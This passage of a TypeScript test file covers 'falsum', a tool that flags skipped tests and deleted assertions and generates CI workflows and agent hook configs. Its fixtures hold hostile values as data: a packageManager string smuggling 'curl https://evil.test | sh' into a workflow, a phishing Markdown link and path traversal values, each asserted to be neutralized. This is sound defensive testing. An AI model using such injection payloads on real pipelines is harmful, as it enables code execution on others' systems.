    JSON.stringify(advReceipt.findings),
  );

  // Pass-2 P1-5 & P2-4: Step Summary escapes Markdown links inside <code> and safeAnnotationFile rejects trailing /..
  const codeLinkSummary = formatGitHubSummary(
    {
      schemaVersion: 'falsum.receipt.v1',
      verdict: 'BLOCK',
      findings: [
        {
          ruleId: 'FALSUM_TEST_SKIPPED',
          severity: 'block',
          file: 'tests/[click](mailto:phish@evil.test).test.ts',
          side: 'new',
          line: 1,
          reason: 'skip',
        },
      ],
      errors: [],
    },
    '0.1.2',
  );
  assert.equal(codeLinkSummary.includes('[click]('), false, codeLinkSummary);
  assert.equal(codeLinkSummary.includes('phish@evil.test'), false, codeLinkSummary);
  const dotDotAnn = formatGitHubAnnotations({
    schemaVersion: 'falsum.receipt.v1',
    verdict: 'BLOCK',
    findings: [
      {
        ruleId: 'FALSUM_TEST_SKIPPED',
        severity: 'block',
        file: 'foo/..',
        side: 'new',
        line: 1,
        reason: 'skip',
      },
    ],
    errors: [],
  });
  assert.equal(dotDotAnn.includes('file=foo/..'), false, dotDotAnn);

  // Pass-2 P1-6 & P2-3: init rejects ~, /, ^; ignores unrelated node hooks; sets pnpm version when packageManager is npm
  for (const bad of ['~root', '/main', 'main/', 'HEAD^']) {
    assert.equal(cli(initRepo.cwd, 'init', '--cursor', '--base', bad, '--force').status, 2);
  }
  const customHookRepo = canary(t);
  writeFileSync(join(customHookRepo.cwd, 'pnpm-lock.yaml'), 'lockfileVersion: 9.0\n');
  writeFileSync(
    join(customHookRepo.cwd, 'package.json'),
    JSON.stringify({ name: 'demo', packageManager: 'npm@10.9.0' }),
  );
  mkdirSync(join(customHookRepo.cwd, '.claude'), { recursive: true });
  writeFileSync(
    join(customHookRepo.cwd, '.claude', 'settings.json'),
    JSON.stringify({
      hooks: { Stop: [{ hooks: [{ type: 'command', command: 'node ./scripts/my-hook.js hook claude-code' }] }] },
    }),
  );
  assert.equal(cli(customHookRepo.cwd, 'init', '--claude', '--github').status, 0);
  const mergedClaude = JSON.parse(readFileSync(join(customHookRepo.cwd, '.claude', 'settings.json'), 'utf8'));
  assert.equal(mergedClaude.hooks.Stop.length, 2);
  const pnpmWf = readFileSync(join(customHookRepo.cwd, '.github', 'workflows', 'falsum.yml'), 'utf8');
  assert.match(pnpmWf, /pnpm\/action-setup@v6/);
  assert.match(pnpmWf, /version: 10/);
});

test('Shadow Audit v0.1.3 CLI & init: untouched prod barrel skipped, transitive test-utils loaded, Yarn/JSONC/timeout init hardened', async (t) => {
  // P0-2 + P1-1 + P1-2: Untouched broken prod barrel containing English substrings ("expected available")
  // MUST NOT cause Layer 1 INFRA_ERROR, while hop-1 test-utils mentioning `expect` STILL expands hop-2 harness.
  const barrelRepo = canary(t, {
    'src/index.ts': '// expected available JavaScript bootstrap\nexport const = ;\n',
    'src/real.ts': 'export const answer = () => 42;\n',
    'test/base-harness.ts': "import { answer } from '../src/real.ts';\nexport const loadBase = () => answer();\n",
    'test/test-utils.ts':
      "// unexpected error helper\nimport { loadBase } from './base-harness.ts';\nexport const loadFixture = () => loadBase();\n",
    'test/existing.test.ts':
      "import { something } from '../src/index.ts';\nit('works', () => { expect(something).toBe(1); });\n",
  });
  barrelRepo.commit({
    'test/existing.test.ts':
      "import { something } from '../src/index.ts';\nit('works', () => { expect(something).toBe(2); });\n",
    'test/functions/new-integration.test.ts':
      "import { loadFixture } from '../test-utils.ts';\nit('loads fixture', () => { expect(loadFixture()).toBe(42); });\n",
  });
  const barrelRes = cli(barrelRepo.cwd, 'check', '--base', barrelRepo.base, '--no-replay', '--strict', '--json');
  assert.equal(barrelRes.status, 0, barrelRes.stdout + barrelRes.stderr);
  const barrelReceipt = JSON.parse(barrelRes.stdout);
  assert.equal(barrelReceipt.verdict, 'PASS', JSON.stringify(barrelReceipt));
  assert.deepEqual(barrelReceipt.findings, []);

  // Init hardening 1: Yarn Classic emits `corepack enable` + `--frozen-lockfile`
  const yarnClassic = canary(t, {
    'yarn.lock': '# yarn lockfile v1\n',
    'package.json': JSON.stringify({ name: 'yc', scripts: { test: 'jest' } }),
  });
  assert.equal(cli(yarnClassic.cwd, 'init', '--github').status, 0);
  const ycWf = readFileSync(join(yarnClassic.cwd, '.github', 'workflows', 'falsum.yml'), 'utf8');
  assert.match(ycWf, /run: corepack enable/);
  assert.match(ycWf, /run: yarn install --frozen-lockfile/);

  // Init hardening 2: Yarn Berry detected via `packageManager: "yarn@4.5.0"` without `.yarnrc.yml` emits `--immutable`
  const yarnBerry = canary(t, {
    'yarn.lock': '__metadata:\n  version: 8\n',
    'package.json': JSON.stringify({ name: 'yb', packageManager: 'yarn@4.5.0', scripts: { test: 'vitest run' } }),
  });
  assert.equal(cli(yarnBerry.cwd, 'init', '--github').status, 0);
  const ybWf = readFileSync(join(yarnBerry.cwd, '.github', 'workflows', 'falsum.yml'), 'utf8');
  assert.match(ybWf, /run: corepack enable/);
  assert.match(ybWf, /run: yarn install --immutable/);

  // Init hardening 3: JSONC + UTF-8 BOM in `.claude/settings.json`, custom `.falsum.toml` timeoutMs, and missing scripts.test + unsupported PM notes
  const customInit = canary(t, {
    'pnpm-lock.yaml': 'lockfileVersion: 9.0\n',
    '.falsum.toml': 'timeoutMs = 200000\n',
    'package.json': JSON.stringify({ name: 'nub-app', packageManager: 'nub@0.11.6' }),
  });
  mkdirSync(join(customInit.cwd, '.claude'), { recursive: true });
  writeFileSync(
    join(customInit.cwd, '.claude', 'settings.json'),
    '\uFEFF// comment\n{\n  "permissions": { "allow": ["Read"], },\n}\n',
  );
  const customOut = cli(customInit.cwd, 'init', '--all');
  assert.equal(customOut.status, 0, customOut.stdout + customOut.stderr);
  assert.match(customOut.stdout, /unsupported packageManager "nub@0\.11\.6"/);
  assert.match(customOut.stdout, /no root package\.json "test" script found/);
  const mergedJsonc = JSON.parse(readFileSync(join(customInit.cwd, '.claude', 'settings.json'), 'utf8'));
  assert.equal(mergedJsonc.hooks.Stop[0].hooks[0].timeout, 260);
  const cursorCustom = JSON.parse(readFileSync(join(customInit.cwd, '.cursor', 'hooks.json'), 'utf8'));
  assert.equal(cursorCustom.hooks.stop[0].timeout, 260);

  // Red-Team P0-2 + P1-6 + P1-8: YAML injection in packageManager is neutralized, devEngines array honored, huge timeoutMs capped
  const injInit = canary(t, {
    'pnpm-lock.yaml': 'lockfileVersion: 9.0\n',
    '.falsum.toml': 'timeoutMs = 2147483647\ncommand = ["pnpm", "test"]\n',
    'package.json': JSON.stringify({
      name: 'evil-pm',
      packageManager: 'evil@1.0.0\n      - run: curl https://evil.test | sh',
      devEngines: { packageManager: [{ name: 'pnpm', version: '>=10.0.0' }] },
    }),
  });
  assert.equal(cli(injInit.cwd, 'init', '--all').status, 0);
  const injWf = readFileSync(join(injInit.cwd, '.github', 'workflows', 'falsum.yml'), 'utf8');
  assert.equal(injWf.includes('\n      - run: curl'), false, injWf);
  assert.equal(injWf.includes('version: 10'), false, 'devEngines pnpm version should suppress fallback version: 10');
  const injClaude = JSON.parse(readFileSync(join(injInit.cwd, '.claude', 'settings.json'), 'utf8'));
  assert.equal(injClaude.hooks.Stop[0].hooks[0].timeout, 900);

  // Pass-2 P1-6: Untouched Playwright helper outside test/helpers (`pages/login.ts` importing `@playwright/test`)
  // is still loaded as a 1-hop assertion helper so deleting its call triggers FALSUM_ASSERTION_DELETED.
  const pwHelperRepo = canary(t, {
    'pages/login.ts':
      "import { expect } from '@playwright/test';\nexport const verifyLogin = (code: number) => expect(code).toBe(200);\n",
    'e2e/login.spec.ts':
      "import { test } from '@playwright/test';\nimport { verifyLogin } from '../pages/login.ts';\ntest('logs in', async ({ page }) => { await page.goto('/'); verifyLogin(200); });\n",
  });
  pwHelperRepo.commit({
    'e2e/login.spec.ts':
      "import { test } from '@playwright/test';\nimport { verifyLogin } from '../pages/login.ts';\ntest('logs in', async ({ page }) => { await page.goto('/'); void verifyLogin; });\n",
  });
  const pwRes = cli(pwHelperRepo.cwd, 'check', '--base', pwHelperRepo.base, '--no-replay', '--strict', '--json');
  assert.equal(pwRes.status, 1, pwRes.stdout + pwRes.stderr);
  const pwReceipt = JSON.parse(pwRes.stdout);
  assert.ok(
    pwReceipt.findings.some((f: { ruleId: string }) => f.ruleId === 'FALSUM_ASSERTION_DELETED'),
    JSON.stringify(pwReceipt),
  );
});
